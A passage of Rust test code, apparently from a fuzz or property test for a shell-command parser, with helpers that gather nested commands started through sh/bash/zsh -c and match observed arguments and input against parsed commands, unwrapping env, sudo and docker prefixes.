    println!("seed {seed}: {run} commands that stay, of {tried} tried; {from_the_grammar} made by the grammar, the others from the vectors; at most {deep} deep; {starts} programs started");
}

const FOLDERS_IN_TEST: &[&str] = &["/bin", "/usr"];

/// Every simple command that may start: those of `command`, and those of a command in it, as [`look`] reads it too.
/// And how deep the deepest stands.
fn started(command: &str) -> (Vec<Simple>, usize) {
    let (mut all, mut deep) = (Vec::new(), 1);
    for simple in read::read(command).unwrap() {
        if let Some(at) = simple.words.iter().position(|w| matches!(w.text.as_str(), "sh" | "bash" | "zsh")) {
            if let [how, inner] = &simple.words[at + 1..] {
                if matches!(how.text.as_str(), "-c" | "-lc") {
                    let (inner, depth) = started(&inner.text);
                    all.extend(inner);
                    deep = deep.max(depth + 1);
                }
            }
        }
        all.push(simple);
    }
    (all, deep)
}

/// Whether `words`, reading `input`, is what `simple` was read as, or what it runs with its last words.
fn ran(simple: &Simple, words: &[&str], input: &str) -> bool {
    let all: Vec<_> = simple.words.iter().skip_while(|w| w.assign.is_some()).collect();
    let wraps = all.first().is_some_and(|w| matches!(w.text.as_str(), "env" | "sudo" | "docker"));
    ran_as(simple, &all, words, input) || (wraps && (1..all.len()).any(|from| ran_as(simple, &all[from..], words, input)))
}

fn ran_as(simple: &Simple, read: &[&read::Word], words: &[&str], input: &str) -> bool {
    let loose = read.iter().any(|w| w.loose || w.glob);
    let fits = |w: &read::Word, got: &str| {
        let mut parts = w.text.split(read::VAR);
        let first = parts.next().unwrap();
        let mut rest = match got.strip_prefix(first) {
            Some(rest) => rest,
            // `~/x`
            None if w.text.starts_with('~') => return true,
            None => return false,
        };
        for part in parts {
            match rest.find(part) {
                Some(at) => rest = &rest[at + part.len()..],
                None => return false,
            }
        }
        w.vars || rest.is_empty()
    };
    let same = if loose { read.first().is_some_and(|w| w.text == words[0]) } else { read.len() == words.len() && read.iter().zip(words).all(|(w, got)| fits(w, got)) };
    // A command in another one reads what that one was given.
    same && match &simple.input {
        _ if input == "\u{3}" => true,
        Input::Nothing => true,
        Input::Piped | Input::Other => true,
        // A here-string gets a line's end, and may hold a variable.
        Input::Text(text) => text.contains(read::VAR) || input == text || input.strip_suffix('\n') == Some(text),
    }
}
